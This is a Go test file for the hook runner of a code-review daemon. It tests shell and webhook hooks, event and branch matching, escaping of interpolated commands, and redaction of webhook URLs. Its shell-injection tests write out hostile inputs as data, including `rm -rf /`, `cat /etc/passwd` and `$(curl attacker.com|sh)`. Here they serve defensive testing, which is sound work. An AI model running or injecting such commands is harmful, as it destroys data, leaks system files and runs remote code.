package hookrun

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"log"
	"net/http"
	"net/http/httptest"
	neturl "net/url"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"testing/synctest"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"go.kenn.io/roborev/internal/config"
	"go.kenn.io/roborev/internal/daemon/daemontest"
	"go.kenn.io/roborev/internal/daemon/events"
	"go.kenn.io/roborev/internal/daemonapi"
	"go.kenn.io/roborev/internal/storage"
)

func TestHookRunnerShutdownStopsHungShellHook(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("requires sh")
	}
	for _, tc := range []struct {
		name, suffix   string
		exitsNaturally bool
	}{
		{"shell running", " wait", false},
		{"child holds output", " exit 7", true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			pidsTmp := filepath.Join(dir, "pids.tmp")
			pidsFile := filepath.Join(dir, "pids")
			command := fmt.Sprintf(
				"echo $((20+22)); sleep 30 & printf '%%d %%d\\n' \"$$\" \"$!\" > %s && mv %s %s;%s",
				daemonapi.ShellEscape(pidsTmp), daemonapi.ShellEscape(pidsTmp), daemonapi.ShellEscape(pidsFile), tc.suffix,
			)
			cfg := &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: command}}}
			var logs bytes.Buffer
			b := events.NewBroadcaster()
			hr := NewHookRunner(daemontest.NewStaticConfig(cfg), b, log.New(&logs, "", 0))
			hr.ShutdownGrace = 200 * time.Millisecond
			hr.outputGrace = 50 * time.Millisecond
			shutdown := sync.OnceFunc(hr.Shutdown)
			t.Cleanup(shutdown)
			b.Broadcast(daemonapi.Event{Type: "review.completed"})
			// External subprocesses are invisible to testing/synctest.
			var shellPID, childPID int
			require.Eventually(t, func() bool {
				data, err := os.ReadFile(pidsFile)
				if err != nil {
					return false
				}
				fields := strings.Fields(string(data))
				if len(fields) != 2 {
					return false
				}
				var parseErr error
				shellPID, parseErr = strconv.Atoi(fields[0])
				if parseErr != nil {
					return false
				}
				childPID, parseErr = strconv.Atoi(fields[1])
				return parseErr == nil
			}, 3*time.Second, 10*time.Millisecond)
			child, err := os.FindProcess(childPID)
			require.NoError(t, err)
			t.Cleanup(func() { _ = child.Kill(); _ = child.Release() })
			shellAlive := func() bool {
				return exec.CommandContext(t.Context(), "sh", "-c", "kill -0 "+strconv.Itoa(shellPID)).Run() == nil
			}
			if tc.exitsNaturally {
				require.Eventually(t, func() bool { return !shellAlive() }, 3*time.Second, 10*time.Millisecond)
			}
			done := make(chan struct{})
			go func() { shutdown(); close(done) }()
			require.Eventually(t, func() bool {
				select {
				case <-done:
					return true
				default:
					return false
				}
			}, 3*time.Second, 10*time.Millisecond)
			if tc.exitsNaturally {
				assert.NotContains(t, logs.String(), "Hook stopped at shutdown")
				assert.Contains(t, logs.String(), "Hook error")
			} else {
				assert.Contains(t, logs.String(), "Hook stopped at shutdown")
				assert.Contains(t, logs.String(), "shell killed; child processes may continue")
				assert.False(t, shellAlive())
			}
			assert.Contains(t, logs.String(), "\n42\n")
			assert.Contains(t, logs.String(), fmt.Sprintf("cmd=%q", command))
		})
	}
}

func TestHookRunnerShutdownLetsFastHookFinish(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("requires sh")
	}
	marker := filepath.Join(t.TempDir(), "finished")
	cfg := &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: "sleep 0.05; touch " + daemonapi.ShellEscape(marker)}}}
	var logs bytes.Buffer
	b := events.NewBroadcaster()
	hr := NewHookRunner(daemontest.NewStaticConfig(cfg), b, log.New(&logs, "", 0))
	hr.ShutdownGrace = 2 * time.Second
	b.Broadcast(daemonapi.Event{Type: "review.completed"})
	hr.Shutdown()
	require.ErrorIs(t, hr.shellCtx.Err(), context.Canceled)
	assert.FileExists(t, marker)
	assert.NotContains(t, logs.String(), "Hook stopped at shutdown")
}

func TestHookRunnerWaitsForBackgroundOutput(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("requires sh")
	}
	marker := filepath.Join(t.TempDir(), "finished")
	command := fmt.Sprintf("(sleep 0.3; echo late-output; touch %s) &", daemonapi.ShellEscape(marker))
	cfg := &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: command}}}
	var logs bytes.Buffer
	b := events.NewBroadcaster()
	hr := NewHookRunner(daemontest.NewStaticConfig(cfg), b, log.New(&logs, "", 0))
	// The output comes later than this. Only a shutdown may cut a hook off.
	hr.outputGrace = 50 * time.Millisecond
	b.Broadcast(daemonapi.Event{Type: "review.completed"})
	hr.WaitUntilIdle()
	hr.Stop()
	assert.FileExists(t, marker)
	assert.Contains(t, logs.String(), "): late-output\n")
}

func TestHookRunnerShutdownStopsPowerShellHook(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("requires PowerShell on Windows")
	}
	dir := t.TempDir()
	markerTmp := filepath.Join(dir, "started.tmp")
	marker := filepath.Join(dir, "started")
	finished := filepath.Join(dir, "finished")
	script := filepath.Join(dir, "child.ps1")
	childScript := "Write-Output child-ready; [IO.File]::WriteAllText(" + daemonapi.ShellEscape(markerTmp) + ", [string]$PID); [IO.File]::Move(" + daemonapi.ShellEscape(markerTmp) + ", " + daemonapi.ShellEscape(marker) + "); Start-Sleep -Seconds 30; [IO.File]::WriteAllText(" + daemonapi.ShellEscape(finished) + ", 'done')"
	require.NoError(t, os.WriteFile(script, []byte(childScript), 0o600))
	command := "& powershell.exe -NoProfile -ExecutionPolicy Bypass -File " + daemonapi.ShellEscape(script)
	cfg := &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: command}}}
	var logs bytes.Buffer
	b := events.NewBroadcaster()
	hr := NewHookRunner(daemontest.NewStaticConfig(cfg), b, log.New(&logs, "", 0))
	hr.ShutdownGrace = 200 * time.Millisecond
	shutdown := sync.OnceFunc(hr.Shutdown)
	t.Cleanup(shutdown)
	b.Broadcast(daemonapi.Event{Type: "review.completed"})
	// External subprocesses are invisible to testing/synctest.
	var pid int
	require.Eventually(t, func() bool {
		data, err := os.ReadFile(marker)
		if err != nil {
			return false
		}
		var parseErr error
		pid, parseErr = strconv.Atoi(strings.TrimSpace(string(data)))
		return parseErr == nil
	}, 10*time.Second, 10*time.Millisecond)
	child, err := os.FindProcess(pid)
	require.NoError(t, err)
	t.Cleanup(func() { _ = child.Kill(); _ = child.Release() })
	done := make(chan struct{})
	go func() { shutdown(); close(done) }()
	require.Eventually(t, func() bool {
		select {
		case <-done:
			return true
		default:
			return false
		}
	}, 5*time.Second, 10*time.Millisecond)
	assert.NoFileExists(t, finished)
	assert.Contains(t, logs.String(), fmt.Sprintf("Hook stopped at shutdown (cmd=%q", command))
	assert.Contains(t, logs.String(), "shell killed; child processes may continue")
	assert.Contains(t, logs.String(), "child-ready")
}

// setupRunner initializes a HookRunner and Broadcaster for testing.
func setupRunner(t *testing.T, cfg *config.Config) (*HookRunner, events.Broadcaster) {
	t.Helper()
	b := events.NewBroadcaster()
	hr := NewHookRunner(daemontest.NewStaticConfig(cfg), b, log.Default())
	t.Cleanup(hr.Stop)
	return hr, b
}

// noopCmd returns a platform-appropriate no-op shell command.
func noopCmd() string {
	if runtime.GOOS == "windows" {
		return "Write-Output ok"
	}
	return "true"
}

type gatedHookConfig struct {
	cfg     *config.Config
	once    sync.Once
	entered chan struct{}
	release chan struct{}
}

func (g *gatedHookConfig) Config() *config.Config {
	g.once.Do(func() {
		close(g.entered)
		<-g.release
	})
	return g.cfg
}

func TestHookRunnerFiresEveryEventInBurst(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		const eventCount = 60
		dir := t.TempDir()
		g := &gatedHookConfig{
			cfg:     &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: daemontest.TouchCmd(filepath.Join(dir, "job-{job_id}"))}}},
			entered: make(chan struct{}), release: make(chan struct{}),
		}
		b := events.NewBroadcaster()
		hr := NewHookRunner(g, b, log.Default())
		t.Cleanup(hr.Stop)
		release := sync.OnceFunc(func() { close(g.release) })
		t.Cleanup(release)
		b.Broadcast(daemonapi.Event{Type: "review.completed", JobID: 0})
		<-g.entered
		for i := 1; i < eventCount; i++ {
			b.Broadcast(daemonapi.Event{Type: "review.completed", JobID: int64(i)})
		}
		release()
		hr.WaitUntilIdle()
		for i := range eventCount {
			_, err := os.Stat(filepath.Join(dir, fmt.Sprintf("job-%d", i)))
			assert.NoError(t, err)
		}
	})
}

// pwdCmd returns a platform-appropriate shell command to write the cwd to a file.
func pwdCmd(path string) string {
	if runtime.GOOS == "windows" {
		return "[IO.File]::WriteAllText('" + filepath.ToSlash(path) + "', (Get-Location).Path)"
	}
	return "pwd > " + path
}

func TestMatchEvent(t *testing.T) {
	tests := []struct {
		pattern   string
		eventType string
		want      bool
	}{
		{"review.failed", "review.failed", true},
		{"review.completed", "review.completed", true},
		{"review.failed", "review.completed", false},
		{"review.*", "review.failed", true},
		{"review.*", "review.completed", true},
		{"review.*", "review.started", true},
		{"review.*", "other.event", false},
		{"other.*", "review.failed", false},
	}

	for _, tt := range tests {
		got := matchEvent(tt.pattern, tt.eventType)
		assert.Equal(t, tt.want, got, "matchEvent(%q, %q) = %v, want %v", tt.pattern, tt.eventType, got, tt.want)
	}
}

func TestMatchBranch(t *testing.T) {
	tests := []struct {
		name     string
		patterns []string
		branch   string
		want     bool
	}{
		{"empty allowlist matches any", nil, "main", true},
		{"empty allowlist matches empty branch", nil, "", true},
		{"exact match", []string{"main"}, "main", true},
		{"exact mismatch", []string{"main"}, "develop", false},
		{"prefix is not a substring match", []string{"main"}, "main2", false},
		{"filter set, empty branch fails closed", []string{"main"}, "", false},
		{"glob matches", []string{"release/*"}, "release/1.2", true},
		{"glob does not cross slash", []string{"release/*"}, "release/1/2", false},
		{"any pattern in the list matches", []string{"main", "release/*"}, "release/9", true},
		{"malformed pattern never matches", []string{"["}, "main", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			assert.Equal(t, tt.want, MatchBranch(tt.patterns, tt.branch))
		})
	}
}

func TestInterpolate(t *testing.T) {
	event := daemonapi.Event{
		JobID:    42,
		Repo:     "/home/user/myrepo",
		RepoName: "myrepo",
		SHA:      "abc123def456",
		Agent:    "codex",
		Verdict:  "F",
		Findings: "High — missing input validation in handler",
		Error:    "agent timeout",
	}

	tests := []struct {
		cmd  string
		want string
	}{
		{
			"echo {job_id} {sha}",
			"echo 42 'abc123def456'",
		},
		{
			"notify --repo {repo_name} --verdict {verdict}",
			"notify --repo 'myrepo' --verdict 'F'",
		},
		{
			"log {error}",
			"log 'agent timeout'",
		},
		{
			`echo "{error}"`,
			`echo "'agent timeout'"`,
		},
		{
			"process {findings}",
			"process 'High — missing input validation in handler'",
		},
		{
			"",
			"",
		},
	}

	for _, tt := range tests {
		got := interpolate(tt.cmd, event)
		assert.Equal(t, tt.want, got, "interpolate(%q)", tt.cmd)
	}

	event.Verdict = ""
	assert.Equal(t, "echo ''", interpolate("echo {verdict}", event))
}

func TestInterpolateShellInjection(t *testing.T) {
	// Test with payloads that attempt to break out of quoting and execute commands.
	// We assert safety properties rather than exact output to avoid testing
	// ShellEscape against itself.
	payloads := []string{
		"'; rm -rf / #",
		"`rm -rf /`",
		"$(rm -rf /)",
		"a; echo pwned",
		"a & echo pwned",
		"a | cat /etc/passwd",
	}

	for _, payload := range payloads {
		// Test via both {error} and {findings} since findings contain arbitrary agent output
		event := daemonapi.Event{JobID: 1, Repo: "/repo", Error: payload, Findings: payload}
		got := interpolate("echo {error}", event)
		gotFindings := interpolate("echo {findings}", event)

		for _, result := range []string{got, gotFindings} {
			prefix := "echo "
			require.False(t, !strings.HasPrefix(result, prefix) || len(result) <= len(prefix)+1, "payload %q: unexpected format (too short or wrong prefix): %q", payload, result)
			val := result[len(prefix):]
			assert.False(t, val[0] != '\'' || val[len(val)-1] != '\'', "payload %q: not single-quoted: %q", payload, result)
			substr := payload[:4]
			assert.Contains(t, val, substr, "payload %q: escaped value doesn't contain expected substring %q: %q", payload, substr, val)
		}
	}
}

func TestBeadsCommand(t *testing.T) {
	event := daemonapi.Event{
		Type:     "review.failed",
		JobID:    7,
		Repo:     "/home/user/myrepo",
		RepoName: "myrepo",
		SHA:      "abc123def456",
		Agent:    "codex",
		Error:    "timeout",
	}

	cmd := beadsCommand(event)
	require.NotEmpty(t, cmd)
	assert.Contains(t, cmd, "bd create")
	assert.Contains(t, cmd, "roborev show 7")

	// Completed with pass should return empty
	event.Type = "review.completed"
	event.Verdict = "P"
	cmd = beadsCommand(event)
	assert.Empty(t, cmd)

	// Completed with fail should return a command
	event.Verdict = "F"
	cmd = beadsCommand(event)
	require.NotEmpty(t, cmd)
	assert.Contains(t, cmd, "-p 2")
	assert.Contains(t, cmd, "roborev-fix skill on job 7")
}

func TestBeadsCommandPanelRange(t *testing.T) {
	for _, event := range []daemonapi.Event{
		{Type: "review.completed", Verdict: "F", SHA: "123456789..abcdef123"},
		{Type: "review.failed", SHA: "123456789...abcdef123"},
	} {
		t.Run(event.Type, func(t *testing.T) {
			event.PanelRole = storage.PanelRoleMember
			assert.Empty(t, beadsCommand(event))

			event.PanelRole = storage.PanelRoleSynthesis
			assert.Contains(t, beadsCommand(event), "(abcdef1)")
		})
	}
}

func TestBeadsCommandShortSHA(t *testing.T) {
	event := daemonapi.Event{
		Type:     "review.failed",
		JobID:    1,
		Repo:     "/repo",
		RepoName: "repo",
		SHA:      "abcdef1234567890",
	}
	cmd := beadsCommand(event)
	assert.Contains(t, cmd, "abcdef1")
	assert.NotContains(t, cmd, "abcdef1234567890")
}

func TestBeadsCommandShellEscape(t *testing.T) {
	event := daemonapi.Event{
		Type:     "review.failed",
		JobID:    1,
		Repo:     "/repo",
		RepoName: "$(curl attacker.com|sh)",
		SHA:      "abc123",
	}
	cmd := beadsCommand(event)
	// Must use single quotes so the shell does not expand $()
	assert.NotContains(t, cmd, `"$(curl`, "title must not be double-quoted; got %q", cmd)
	assert.Contains(t, cmd, "'", "title should be single-quoted; got %q", cmd)
}

func TestResolveCommand(t *testing.T) {
	event := daemonapi.Event{
		Type:  "review.failed",
		JobID: 5,
		Repo:  "/repo",
		SHA:   "abc123",
		Agent: "codex",
	}

	// Custom command
	hook := config.HookConfig{
		Event:   "review.failed",
		Command: "echo {job_id}",
	}
	cmd := resolveCommand(hook, event)
	// job_id is numeric, not shell-escaped
	assert.Equal(t, "echo 5", cmd)

	// Beads type
	hook = config.HookConfig{
		Event: "review.failed",
		Type:  "beads",
	}
	cmd = resolveCommand(hook, event)
	assert.NotEmpty(t, cmd)
}

func TestHookRunnerFiresOnlyMatchingHooks(t *testing.T) {
	for _, tc := range []struct {
		eventType string
		wantFired bool
	}{
		{"review.completed", true},
		{"review.failed", false},
	} {
		t.Run(tc.eventType, func(t *testing.T) {
			tmpDir := t.TempDir()
			markerFile := filepath.Join(tmpDir, "hook-fired")
			cfg := &config.Config{
				Hooks: []config.HookConfig{
					{Event: "review.completed", Command: daemontest.TouchCmd(markerFile)},
				},
			}
			hr, broadcaster := setupRunner(t, cfg)

			broadcaster.Broadcast(daemonapi.Event{
				Type: tc.eventType, TS: time.Now(), JobID: 1, Repo: tmpDir,
				RepoName: "test", SHA: "abc123", Agent: "test", Verdict: "P",
			})

			hr.WaitUntilIdle()
			if tc.wantFired {
				assert.FileExists(t, markerFile)
			} else {
				assert.NoFileExists(t, markerFile, "hook should not fire for a non-matching event")
			}
		})
	}
}

func TestHookRunnerGoalReviewEvents(t *testing.T) {
	assert := assert.New(t)
	tmpDir := t.TempDir()
	goalMarker := filepath.Join(tmpDir, "goal-hook")
	codeMarker := filepath.Join(tmpDir, "code-hook")
	events := make(chan daemonapi.Event, 1)
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var event daemonapi.Event
		assert.NoError(json.NewDecoder(r.Body).Decode(&event))
		events <- event
		w.WriteHeader(http.StatusNoContent)
	}))
	t.Cleanup(server.Close)
	hr, broadcaster := setupRunner(t, &config.Config{Hooks: []config.HookConfig{
		{Event: "goal_review.completed", Command: daemontest.TouchCmd(goalMarker)},
		{Event: "goal_review.*", Type: "webhook", URL: server.URL},
		{Event: "review.*", Command: daemontest.TouchCmd(codeMarker)},
	}})
	broadcaster.Broadcast(daemonapi.Event{
		Type: "goal_review.completed", JobID: 7, Repo: tmpDir,
		SHA: strings.Repeat("a", 64), Verdict: "F", Findings: "Missing acceptance criteria",
	})
	hr.WaitUntilIdle()
	assert.FileExists(goalMarker)
	assert.NoFileExists(codeMarker)
	require.Len(t, events, 1)
	event := <-events
	assert.Equal("goal_review.completed", event.Type)
	assert.EqualValues(7, event.JobID)
	assert.Equal("Missing acceptance criteria", event.Findings)

	assert.Empty(beadsCommand(event), "code-review issue hooks do not process intent findings")
	_, create := kataCreateRequest(config.HookConfig{Type: "kata"}, event, kataCommit{})
	assert.False(create, "goal-review findings must not feed back into the watched task graph")
}

func TestHookRunnerWorkingDirectory(t *testing.T) {
	tmpDir := t.TempDir()
	markerFile := filepath.Join(tmpDir, "pwd-test")

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.failed", Command: pwdCmd(markerFile)},
		},
	}

	hr, broadcaster := setupRunner(t, cfg)

	broadcaster.Broadcast(daemonapi.Event{
		Type:     "review.failed",
		TS:       time.Now(),
		JobID:    1,
		Repo:     tmpDir,
		RepoName: "test",
		SHA:      "abc",
		Agent:    "test",
		Error:    "fail",
	})

	hr.WaitUntilIdle()
	data, err := os.ReadFile(markerFile)
	require.NoError(t, err)
	require.NotEmpty(t, data)
	dataStr := string(data)

	got := filepath.Clean(strings.TrimSpace(dataStr))
	want := filepath.Clean(tmpDir)
	// On Windows, resolve 8.3 short paths to long paths for comparison
	if runtime.GOOS == "windows" {
		if g, err := filepath.EvalSymlinks(got); err == nil {
			got = g
		}
		if w, err := filepath.EvalSymlinks(want); err == nil {
			want = w
		}
	}
	equal := got == want
	if runtime.GOOS == "windows" {
		equal = strings.EqualFold(got, want)
	}
	assert.True(t, equal, "hook ran in %q, want %q", got, want)
}

func TestHookRunnerBranchFilter(t *testing.T) {
	tmpDir := t.TempDir()
	markerFile := filepath.Join(tmpDir, "branch-hook-fired")

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.completed", Branches: []string{"main"}, Command: daemontest.TouchCmd(markerFile)},
		},
	}

	hr, broadcaster := setupRunner(t, cfg)

	// A review on a branch outside the allowlist must not fire the hook.
	broadcaster.Broadcast(daemonapi.Event{
		Type:     "review.completed",
		TS:       time.Now(),
		JobID:    1,
		Repo:     tmpDir,
		RepoName: "test",
		SHA:      "abc",
		Branch:   "feature/x",
		Agent:    "test",
		Verdict:  "F",
	})
	hr.WaitUntilIdle()
	assert.NoFileExists(t, markerFile, "hook should not fire for a branch outside the allowlist")

	// The same hook fires once the review runs on an allowed branch.
	broadcaster.Broadcast(daemonapi.Event{
		Type:     "review.completed",
		TS:       time.Now(),
		JobID:    2,
		Repo:     tmpDir,
		RepoName: "test",
		SHA:      "def",
		Branch:   "main",
		Agent:    "test",
		Verdict:  "F",
	})
	hr.WaitUntilIdle()
	assert.FileExists(t, markerFile)
}

func TestHookRunnerWebhookPostsEventJSON(t *testing.T) {
	type webhookRequest struct {
		header http.Header
		event  map[string]any
	}

	reqCh := make(chan webhookRequest, 1)
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		defer r.Body.Close()

		var payload map[string]any
		if !assert.NoError(t, json.NewDecoder(r.Body).Decode(&payload), "decode webhook payload") {
			w.WriteHeader(http.StatusBadRequest)
			return
		}

		reqCh <- webhookRequest{header: r.Header.Clone(), event: payload}
		w.WriteHeader(http.StatusNoContent)
	}))
	defer server.Close()

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.completed", Type: "webhook", URL: server.URL},
		},
	}

	hr, broadcaster := setupRunner(t, cfg)
	broadcaster.Broadcast(daemonapi.Event{
		Type:     "review.completed",
		TS:       time.Date(2026, 2, 25, 14, 30, 0, 0, time.UTC),
		JobID:    42,
		Repo:     "/Users/wesm/code/roborev",
		RepoName: "roborev",
		SHA:      "abc123def456",
		Agent:    "claude-code",
		Verdict:  "F",
		Findings: "Missing validation in handler",
	})

	hr.WaitUntilIdle()

	select {
	case req := <-reqCh:
		require.Equal(t, "application/json", req.header.Get("Content-Type"))
		require.Equal(t, "review.completed", req.event["type"])
		require.Equal(t, "2026-02-25T14:30:00Z", req.event["ts"])
		require.InDelta(t, 42, req.event["job_id"], 0)
		require.Equal(t, "Missing validation in handler", req.event["findings"])
	case <-time.After(2 * time.Second):
		require.Condition(t, func() bool {
			return false
		}, "timed out waiting for webhook request")
	}
}

func TestHookRunnerWebhookLogsHTTPError(t *testing.T) {
	var buf bytes.Buffer
	logger := log.New(&buf, "", 0)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, "boom", http.StatusBadGateway)
	}))
	defer server.Close()

	webhookURL, err := neturl.Parse(server.URL)
	require.NoError(t, err, "parse server URL")
	webhookURL.User = neturl.UserPassword("token", "secret")
	webhookURL.Path = "/services/team/webhook"
	webhookURL.RawQuery = "api_key=12345"
	webhookURL.Fragment = "frag"

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.failed", Type: "webhook", URL: webhookURL.String()},
		},
	}

	hr := &HookRunner{CfgGetter: daemontest.NewStaticConfig(cfg), Logger: logger}
	hr.handleEvent(daemonapi.Event{
		Type:  "review.failed",
		JobID: 7,
		Repo:  t.TempDir(),
		Error: "agent timeout",
	})

	hr.wg.Wait()

	logOutput := buf.String()
	require.Contains(t, logOutput, "Webhook error")
	require.Contains(t, logOutput, "502 Bad Gateway")
	require.False(t, strings.Contains(logOutput, "token") || strings.Contains(logOutput, "secret"), "expected credentials to be redacted from log, got %q", logOutput)
	require.False(t, strings.Contains(logOutput, "api_key") || strings.Contains(logOutput, "12345") || strings.Contains(logOutput, "frag"), "expected query string and fragment to be redacted from log, got %q", logOutput)
	require.Contains(t, logOutput, "/...")
	require.NotContains(t, logOutput, "/services")
}

func TestHookRunnerWebhookDoesNotFollowRedirects(t *testing.T) {
	for _, status := range []int{
		http.StatusMovedPermanently,
		http.StatusFound,
		http.StatusSeeOther,
		http.StatusTemporaryRedirect,
		http.StatusPermanentRedirect,
	} {
		t.Run(http.StatusText(status), func(t *testing.T) {
			var postCalls, targetCalls atomic.Int32
			target := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				targetCalls.Add(1)
				w.WriteHeader(http.StatusOK)
			}))
			defer target.Close()

			locURL, err := neturl.Parse(target.URL)
			require.NoError(t, err)
			locURL.User = neturl.UserPassword("redir-user", "redir-secret")
			locURL.Path = "/v2/hook-token"
			locURL.RawQuery = "api_key=leak-me"

			redirectServer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				postCalls.Add(1)
				w.Header().Set("Location", locURL.String())
				w.WriteHeader(status)
			}))
			defer redirectServer.Close()

			var buf bytes.Buffer
			cfg := &config.Config{
				Hooks: []config.HookConfig{
					{Event: "review.completed", Type: "webhook", URL: redirectServer.URL + "/v1/old-token"},
				},
			}
			hr := &HookRunner{CfgGetter: daemontest.NewStaticConfig(cfg), Logger: log.New(&buf, "", 0)}
			hr.handleEvent(daemonapi.Event{
				Type:  "review.completed",
				JobID: 11,
				Repo:  t.TempDir(),
			})
			hr.wg.Wait()

			assert.Equal(t, int32(1), postCalls.Load())
			assert.Equal(t, int32(0), targetCalls.Load(), "webhook must not follow %d redirect", status)

			logOutput := buf.String()
			assert.Contains(t, logOutput, "Webhook error")
			assert.Contains(t, logOutput, fmt.Sprintf("%d %s", status, http.StatusText(status)))
			assert.Contains(t, logOutput, fmt.Sprintf("redirect to %q; redirects are not followed", target.URL+"/..."))
			assert.NotContains(t, logOutput, "redir-user")
			assert.NotContains(t, logOutput, "redir-secret")
			assert.NotContains(t, logOutput, "hook-token")
			assert.NotContains(t, logOutput, "leak-me")
			assert.NotContains(t, logOutput, "old-token")
		})
	}

	t.Run("relative Location resolves and redacts", func(t *testing.T) {
		var calls atomic.Int32
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			calls.Add(1)
			w.Header().Set("Location", "/v2/new-secret?token=xyz")
			w.WriteHeader(http.StatusPermanentRedirect)
		}))
		defer server.Close()

		var buf bytes.Buffer
		cfg := &config.Config{
			Hooks: []config.HookConfig{
				{Event: "review.completed", Type: "webhook", URL: server.URL + "/v1/old"},
			},
		}
		hr := &HookRunner{CfgGetter: daemontest.NewStaticConfig(cfg), Logger: log.New(&buf, "", 0)}
		hr.handleEvent(daemonapi.Event{Type: "review.completed", JobID: 12, Repo: t.TempDir()})
		hr.wg.Wait()

		assert.Equal(t, int32(1), calls.Load())
		logOutput := buf.String()
		assert.Contains(t, logOutput, fmt.Sprintf("redirect to %q; redirects are not followed", server.URL+"/..."))
		assert.NotContains(t, logOutput, "new-secret")
		assert.NotContains(t, logOutput, "xyz")
	})
}

func TestRedactWebhookURL(t *testing.T) {
	tests := []struct {
		name string
		in   string
		want string
	}{
		{
			name: "userinfo query and fragment are removed",
			in:   "https://token:secret@example.com/services/team/webhook?api_key=123#frag",
			want: "https://example.com/...",
		},
		{
			name: "single path segment is fully redacted",
			in:   "https://example.com/webhook",
			want: "https://example.com/...",
		},
		{
			name: "no path is preserved as-is",
			in:   "https://example.com",
			want: "https://example.com",
		},
		{
			name: "invalid URL is hidden",
			in:   "://token@example.com",
			want: "<invalid webhook url>",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			require.Equal(t, tt.want, RedactWebhookURL(tt.in))
		})
	}
}

func TestRedactURLError(t *testing.T) {
	inner := fmt.Errorf("connection refused")
	urlErr := &neturl.Error{
		Op:  "Post",
		URL: "https://hooks.example.com/secret-token",
		Err: inner,
	}

	got := RedactURLError(urlErr)
	require.ErrorIs(t, got, inner)
	require.NotContains(t, got.Error(), "secret-token", "redacted error still contains secret")

	plain := fmt.Errorf("some other error")
	require.ErrorIs(t, RedactURLError(plain), plain, "non-url.Error should be returned as-is")
}

func TestHooksSliceNotAliased(t *testing.T) {
	// Verify that repo hooks don't leak into the global config's Hooks slice
	tmpDir := t.TempDir()
	markerGlobal := filepath.Join(tmpDir, "global-fired")
	markerRepo := filepath.Join(tmpDir, "repo-fired")

	globalHooks := []config.HookConfig{
		{Event: "review.failed", Command: daemontest.TouchCmd(markerGlobal)},
	}
	cfg := &config.Config{
		Hooks: globalHooks,
	}

	// Write a repo config with an additional hook
	repoDir := t.TempDir()
	writeRepoConfig(t, repoDir, `
[[hooks]]
event = "review.failed"
command = "`+daemontest.TouchCmd(markerRepo)+`"
`)

	hr, broadcaster := setupRunner(t, cfg)

	// Fire event for the repo
	broadcaster.Broadcast(daemonapi.Event{
		Type:  "review.failed",
		TS:    time.Now(),
		JobID: 1,
		Repo:  repoDir,
		SHA:   "abc",
		Agent: "test",
		Error: "fail",
	})

	hr.WaitUntilIdle()
	require.FileExists(t, markerRepo)

	// The global config's Hooks slice must still have exactly 1 element
	assert.Len(t, cfg.Hooks, 1, "global Hooks slice was mutated: len=%d, want 1", len(cfg.Hooks))
}

func TestHookRunnerGlobalAndRepoHooksBothFire(t *testing.T) {
	// Both global and per-repo hooks should fire for the same event
	globalDir := t.TempDir()
	repoDir := t.TempDir()
	globalMarker := filepath.Join(globalDir, "global-fired")
	repoMarker := filepath.Join(repoDir, "repo-fired")

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.failed", Command: daemontest.TouchCmd(globalMarker)},
		},
	}

	// Write repo config with its own hook
	writeRepoConfig(t, repoDir, `
[[hooks]]
event = "review.failed"
command = "`+daemontest.TouchCmd(repoMarker)+`"
`)

	hr, broadcaster := setupRunner(t, cfg)

	broadcaster.Broadcast(daemonapi.Event{
		Type:  "review.failed",
		TS:    time.Now(),
		JobID: 1,
		Repo:  repoDir,
		SHA:   "abc",
		Agent: "test",
		Error: "fail",
	})

	hr.WaitUntilIdle()
	assert.FileExists(t, globalMarker)
	assert.FileExists(t, repoMarker)
}

func TestHookRunnerRepoOnlyHooks(t *testing.T) {
	// Repo hooks fire even when there are no global hooks
	repoDir := t.TempDir()
	markerFile := filepath.Join(repoDir, "repo-only")

	cfg := &config.Config{} // no global hooks

	writeRepoConfig(t, repoDir, `
[[hooks]]
event = "review.completed"
command = "`+daemontest.TouchCmd(markerFile)+`"
`)

	hr, broadcaster := setupRunner(t, cfg)

	broadcaster.Broadcast(daemonapi.Event{
		Type:    "review.completed",
		TS:      time.Now(),
		JobID:   1,
		Repo:    repoDir,
		SHA:     "abc",
		Agent:   "test",
		Verdict: "P",
	})

	hr.WaitUntilIdle()
	assert.FileExists(t, markerFile)
}

func TestHookRunnerRepoHookDoesNotFireForOtherRepo(t *testing.T) {
	// A repo's hooks should not fire for events from a different repo
	repoA := t.TempDir()
	repoB := t.TempDir()
	markerFile := filepath.Join(repoA, "should-not-exist")

	cfg := &config.Config{} // no global hooks

	// Only repoA has hooks
	writeRepoConfig(t, repoA, `
[[hooks]]
event = "review.failed"
command = "`+daemontest.TouchCmd(markerFile)+`"
`)

	hr, broadcaster := setupRunner(t, cfg)

	// Fire event for repoB -- repoA's hooks should NOT fire
	broadcaster.Broadcast(daemonapi.Event{
		Type:  "review.failed",
		TS:    time.Now(),
		JobID: 1,
		Repo:  repoB,
		SHA:   "abc",
		Agent: "test",
		Error: "fail",
	})

	hr.WaitUntilIdle()
